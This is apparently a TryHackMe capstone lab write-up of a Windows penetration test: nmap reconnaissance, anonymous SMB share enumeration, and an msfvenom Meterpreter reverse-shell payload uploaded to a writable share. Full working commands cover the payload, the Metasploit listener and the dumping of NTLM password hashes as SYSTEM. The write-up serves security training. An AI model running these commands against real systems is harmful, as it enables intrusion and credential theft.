# TryHackMe — Capstone Writeup

## Overview

A Windows penetration test involving service enumeration, anonymous SMB share discovery, payload delivery via file upload, Metasploit payload handling, and post-exploitation credential extraction via SYSTEM-level access.

---

## Step 1: Reconnaissance — Service Enumeration

Used `nmap` to identify open services and fingerprint the target:

```bash
nmap -sC -sV 10.114.133.45
```

### Key findings:

|Port|Service|Notes|
|---|---|---|
|135/tcp|msrpc|Microsoft Windows RPC|
|139/tcp|netbios-ssn|Microsoft Windows netbios-ssn|
|445/tcp|microsoft-ds|Version not fingerprinted|
|3389/tcp|ms-wbt-server|RDP, NTLM info leaked|

The `rdp-ntlm-info` script disclosed:

```
Target_Name: CAPSTONE
NetBIOS_Domain_Name: CAPSTONE
NetBIOS_Computer_Name: CAPSTONE
DNS_Domain_Name: capstone
DNS_Computer_Name: capstone
Product_Version: 10.0.17763
```

Build `17763` identifies the host as **Windows Server 2019 / Windows 10 1809**, a standalone (non-domain-joined) machine. This detail directly informed the later choice of a 64-bit payload architecture, since Nmap does not report exploitable vulnerabilities on its own — only the environment details (OS, build, service versions) needed to select a compatible payload.

`smb2-security-mode` showed message signing **enabled but not required**, and no vulnerability scripts flagged a known remote code execution issue (`nmap --script vuln`), ruling out an off-the-shelf Metasploit exploit module in favor of a manual delivery approach.

---

## Step 2: SMB Enumeration — Anonymous Access

Tested for null-session access to SMB shares:

```bash
smbclient -L //10.114.133.45 -N
```

**Result:** Anonymous access permitted, revealing the following shares:

|Share|Type|Comment|
|---|---|---|
|`ADMIN$`|Disk|Remote Admin|
|`C$`|Disk|Default share|
|`internal`|Disk|Internal files|
|`IPC$`|IPC|Remote IPC|
|`public`|Disk|Public uploads|

The `public` share stood out as a writable, non-default share — a likely payload delivery vector.

---

## Step 3: Payload Generation

Based on the OS/build identified in recon (Windows Server 2019, x64), generated a Meterpreter reverse TCP payload as a standalone EXE:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<attacker_ip> LPORT=4444 -f exe -o shell.exe
```

`x64` was chosen over the legacy `x86` namespace since modern Server builds are overwhelmingly 64-bit, and no architecture indicator in the Nmap output suggested otherwise.

---

## Step 4: Payload Delivery — SMB Upload

Uploaded the payload directly to the writable `public` share using `smbclient`'s built-in `put` command (not a separate share path, as `put` is an interactive/one-shot command rather than part of the SMB path):

```bash
smbclient //10.114.133.45/public -N -c "put shell.exe"
```

---

## Step 5: Listener Setup and Callback

Configured a matching handler in Metasploit to catch the reverse connection once the payload executed on the target:

```
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <attacker_ip>
set LPORT 4444
run
```

A Meterpreter session was established, confirmed as running with the highest possible privilege level:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

---

## Step 6: Credential Extraction — Hashdump

### Initial attempt failed:

```
meterpreter > hashdump
[-] priv_passwd_get_sam_hashes: Operation failed: Incorrect function.
```

This is a known limitation of the classic registry-based `hashdump` technique on modern Windows builds (Server 2019 / Win10 1809+), where the SAM hive read method meterpreter relies on internally can break even with full SYSTEM privileges.

### Working method — post-exploitation module:

```
meterpreter > background
msf > use post/windows/gather/hashdump
msf > set SESSION 1
msf > run
```

**Result:** Local NTLM password hashes successfully retrieved.

---

## Vulnerability Summary

|Vulnerability|Location|Impact|
|---|---|---|
|Anonymous/null SMB session|`//10.114.133.45`|Share enumeration without credentials|
|Writable public SMB share|`public` share|Arbitrary payload upload|
|No execution restriction on uploaded binaries|Target host|Remote code execution as SYSTEM|
|Legacy hashdump technique incompatibility|Meterpreter `hashdump`|Bypassed with alternate post module|

---

## Key Takeaways

- **Nmap identifies environment, not vulnerabilities.** OS/build details (e.g. `Product_Version: 10.0.17763`) inform payload _architecture and platform_ selection, but a separate vuln scan (`--script vuln`) or manual research is needed to find an actual exploit path.
- **Anonymous SMB access with a writable share** is a common low-friction delivery vector when no direct RCE exploit is available — no credentials are needed to stage a payload.
- **`smbclient`'s `put` is an interactive command, not a path segment** — attempting to connect to `share/put` as if it were a nested share results in `NT_STATUS_BAD_NETWORK_NAME`.
- **Meterpreter's built-in `hashdump` can fail on modern Windows builds** even with full SYSTEM privileges, due to changes in how the SAM hive is accessed. `post/windows/gather/hashdump` (or the Kiwi extension's `lsa_dump_sam`) provides a more reliable fallback.